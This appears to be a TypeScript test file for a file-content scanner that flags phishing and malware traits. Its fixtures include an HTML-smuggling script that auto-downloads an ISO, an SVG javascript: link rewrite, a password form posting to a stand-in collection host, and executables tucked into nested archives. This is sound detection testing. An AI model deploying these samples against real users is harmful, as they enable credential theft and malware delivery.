  it('SVG javascript: attributes and <set> rewriting a link are script', async () => {
    const svg = '<svg xmlns="http://www.w3.org/2000/svg"><a><set attributeName="href" to="javascript:alert(1)"/><text>Open</text></a></svg>';
    assert.ok(hasTitle(await run(svg, 'a.svg'), /SVG contains script/));
    assert.ok(!hasTitle(await run('<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>', 'ok.svg'), /SVG contains script/));
  });
  it('HTML smuggling with a byte-array literal and bracket access', async () => {
    const arr = Array.from({ length: 600 }, (_, i) => i % 256).join(',');
    const page = html(`<script>var b = new window["Blob"]([new Uint8Array([${arr}])]); var a = document.createElement('a'); a["href"] = URL["createObjectURL"](b); a["download"] = "x.iso"; a.click();</script>`);
    assert.ok(hasTitle(await run(page, 's.html'), /HTML smuggling/));
  });
  it('a protocol-relative form action is an external target and its URL is extracted', async () => {
    const r = await run(html('<form action="//collect.example.test/p" method="post"><input type="password" name="pw"></form>'), 'f.html');
    assert.equal(findingBy(r, /Form collects passwords/)?.severity, 'high');
    assert.ok(r.urls.some((u) => u.host === 'collect.example.test'));
  });
  it('glossary, docProps and customXml parts are read', async () => {
    const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
    const f = zip([
      { name: '[Content_Types].xml', data: '<Types/>' },
      { name: 'word/document.xml', data: `<w:document ${W}><w:body><w:p><w:r><w:t>Hi</w:t></w:r></w:p></w:body></w:document>` },
      { name: 'word/glossary/document.xml', data: `<w:document ${W}><w:body><w:p><w:r><w:t>Verify at https://glossary.example/x now</w:t></w:r></w:p></w:body></w:document>` },
      { name: 'docProps/custom.xml', data: '<Properties><property name="p"><vt:lpwstr>https://custom.example/payload</vt:lpwstr></property></Properties>' },
      { name: 'customXml/item1.xml', data: '<x>https://item.example/a</x>' },
    ]);
    const r = await run(f, 'g.docx');
    for (const h of ['glossary.example', 'custom.example', 'item.example']) assert.ok(r.urls.some((u) => u.host === h), h);
  });
  it('hex and joined-string URLs are decoded', () => {
    const hits: { raw: string; decoded?: string }[] = [];
    urlsFromText('var a = "68747470733a2f2f6865782e6578616d706c652f78"; var b = "\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x65\\x73\\x63\\x2e\\x65\\x78\\x61\\x6d\\x70\\x6c\\x65"; var c = "htt" + "ps://joined.example/p";', 'script', 'e', (h) => hits.push(h), 'script');
    assert.ok(hits.some((h) => h.raw === 'https://hex.example/x' && h.decoded === 'hex'), JSON.stringify(hits));
    assert.ok(hits.some((h) => h.raw.startsWith('http://esc.example') && h.decoded === 'hex'));
    assert.ok(hits.some((h) => h.raw === 'https://joined.example/p' && h.decoded === 'joined'));
  });
  it('executables are flagged by name when they cannot be opened', async () => {
    const z = zip([{ name: 'setup.exe', data: PE_STUB }]);
    // change the compression method to 9 (deflate64) in the local and central headers
    z[8] = 9; const cd = z.length - 22 - (z.length - 22 - u32(z, z.length - 22 + 16)); z[cd + 10] = 9;
    const r = await run(z, 'm.zip');
    assert.ok(r.notOpened.some((n) => /method 9/.test(n.reason)));
    assert.ok(hasTitle(r, /Archive contains an executable/), JSON.stringify(titles(r)));
    let deep: Uint8Array = zip([{ name: 'payload.exe', data: PE_STUB }]);
    for (let i = 0; i < LIMITS.maxDepth + 1; i++) deep = zip([{ name: `l${i}.zip`, data: deep }]); // the payload sits in the first archive past the limit
    assert.ok(hasTitle(await run(deep, 'deep.zip'), /Unopened nested archive lists executables/));
  });
});

/* ------------------------------------------------------------------ L-01 … L-12, I-01 … I-02 */

describe('low findings', () => {
  it('L-03: junk is not given a language', async () => {
    const files = Array.from({ length: 300 }, (_, i) => ({ name: `f${i}.txt`, data: 'x', store: true }));
    assert.ok(!hasTitle(await run(zip(files), 'x.zip'), /Wording could not be analysed/));
    assert.ok(!hasTitle(await run(cfb([{ path: 'WordDocument', data: enc('A'.repeat(5000)) }]), 'a.doc'), /Wording could not be analysed/));
  });
  it('L-04: IPv6, parentheses, namespace hosts in code, tracking parameters, wrapped URLs', () => {
    const hits: { raw: string }[] = [];
    urlsFromText('a https://[2001:db8::1]/p and https://en.wikipedia.org/wiki/Foo_(bar). end', 'text', 'e', (h) => hits.push(h));
    assert.ok(hits.some((h) => h.raw === 'https://[2001:db8::1]/p'), JSON.stringify(hits));
    assert.ok(hits.some((h) => h.raw === 'https://en.wikipedia.org/wiki/Foo_(bar)'));
    assert.equal(trimTail('https://x.example/a).'), 'https://x.example/a');
    const wrapped: { raw: string }[] = [];
    urlsFromText('go to https://x.example/login.php?\nid=42 now', 'text', 'e', (h) => wrapped.push(h));
    assert.ok(wrapped.some((h) => h.raw === 'https://x.example/login.php?id=42'), JSON.stringify(wrapped));
    const c = collectUrls([
      { raw: 'https://www.microsoft.com/download/x.exe', kind: 'macro', entry: 'm' },
      { raw: 'http://schemas.openxmlformats.org/drawingml/2006/main', kind: 'text', entry: 't' },
      { raw: 'https://shop.example/a?utm_source=mail&id=1', kind: 'text', entry: 't' },
      { raw: 'https://shop.example/a?id=1&utm_medium=x', kind: 'text', entry: 't' },
    ]);
    assert.ok(c.records.some((r) => r.host === 'www.microsoft.com'), 'kept in macro code');
    assert.equal(c.ignored, 1, 'the namespace identifier is counted');
    assert.equal(c.records.filter((r) => r.host === 'shop.example').length, 1, 'tracking parameters do not split a URL');
    assert.equal(urlKey('https://a.example/p?utm_source=x&k=1#f'), 'https://a.example/p?k=1#f');
  });
  it('L-07: invisible characters and the path separator are marked in names', () => {
    assert.equal(safeName('a\u200bb'), 'a<U+200B>b');
    assert.equal(safeSegment('a › b.txt'), 'a <U+203A> b.txt');
    assert.ok(nameHazards('in\u200dvoice.exe').includes('invisible-char'));
  });
  it('L-09: token query values are redacted in the graph and the export', async () => {
    assert.equal(redactUrl('https://p.example/login?token=abc123SECRETxyz&lang=en'), 'https://p.example/login?token=REDACTED&lang=en');
    assert.equal(redactUrl('https://p.example/r?to=alice%40corp.example'), 'https://p.example/r?to=REDACTED');
    assert.equal(redactUrl('https://p.example/a?page=2'), 'https://p.example/a?page=2');
    const r = await run('Reset at https://phish.example/login?token=abc123SECRETxyz', 'n.txt');
    const d = normalizeFileContent(r, { collectedAt: '2026-01-01T00:00:00.000Z' });
    const json = JSON.stringify(d);
    assert.ok(!json.includes('abc123SECRETxyz') && json.includes('REDACTED'));
    assert.ok(JSON.stringify(normalizeFileContent(r, { collectedAt: '2026-01-01T00:00:00.000Z' }, { redact: false })).includes('abc123SECRETxyz'));
    const row: UrlRow = { record: r.urls[0], lookup: { status: 'done', result: { url: r.urls[0].url, verdict: 'no_detections', providers: [], signals: [] } as unknown as UrlLookup }, capture: { status: 'idle' } };
    const inv = fileContentInvestigation(r, [row], Date.parse('2026-01-01T00:00:00Z'), 'inv-1');
    assert.ok(!JSON.stringify(inv).includes('abc123SECRETxyz'));
    assert.ok(inv.steps.some((s) => /token-bearing/.test(s.label)));
  });
  it('L-10: OVBA output grows as needed and stays correct', () => {
    const src = enc('Sub A()\r\n' + "Debug.Print \"line\"\r\n".repeat(20_000) + 'End Sub');
    const out = decompressOvba(ovbaCompress(src));
    assert.equal(out?.length, src.length);
    assert.equal(new TextDecoder().decode(out!.subarray(0, 7)), 'Sub A()');
    assert.ok(!readFileSync('shared/fileContent/ovba.ts', 'utf8').includes('new Uint8Array(Math.min(maxOut, 16 * 1024 * 1024))'));
  });
  it('L-11: a DIFAT that repeats a FAT sector still parses, without duplicating the FAT', () => {
    const b = cfb([{ path: 'WordDocument', data: enc('hello world document text') }]);
    const first = u32(b, 0x4c);
    for (let i = 1; i < 109; i++) put32(b, 0x4c + i * 4, first);
    const c = parseCfb(b);
    assert.ok(!('error' in c));
    if (!('error' in c)) assert.equal(new TextDecoder().decode(c.read(c.entries.find((e) => e.name === 'WordDocument')!)!).slice(0, 5), 'hello');
  });
  it('L-12: one string-run extractor', () => {
    const runs = stringRuns(enc('\u0000\u0001hello world\u0000ab\u0000'), { min: 4 });
    assert.deepEqual(runs, ['hello world']);
    assert.ok(readFileSync('shared/fileContent/extract/ole.ts', 'utf8').includes('stringRuns('));
  });
  it('I-02: a damaged directory is reported as damage, not as the entries limit', async () => {
    const z = zip([{ name: 'a.txt', data: 'one' }, { name: 'b.txt', data: 'two' }, { name: 'c.txt', data: 'three' }]);
    const cdOff = u32(z, z.length - 22 + 16);
    const second = cdOff + 46 + u16(z, cdOff + 28);
    z[second] = 0; // break the second directory record's signature
    const dir = readZipDirectory(z)!;
    assert.equal(dir.cut, false);
    const r = await run(z, 'dmg.zip');
    assert.ok(!r.truncated.some((t) => t.limit === 'entries'));
    assert.ok(r.notOpened.some((n) => /directory is damaged/.test(n.reason)));
  });
  it('I-01: the static archive table shows names with markers', () => {
    assert.ok(readFileSync('src/pages/FilePage.tsx', 'utf8').includes('safeName(e.name, 300)'));
  });
  it('a harmless spreadsheet stays quiet after all the changes', async () => {
    const r = await run(xlsx({ formulas: ['SUM(A1:A3)', 'HYPERLINK("https://intranet.example/report","Report")', 'VLOOKUP(A1,B:C,2,FALSE)'] }), 'ok.xlsx');
    assert.equal(level(r), 'no-findings', JSON.stringify(titles(r)));
  });
});
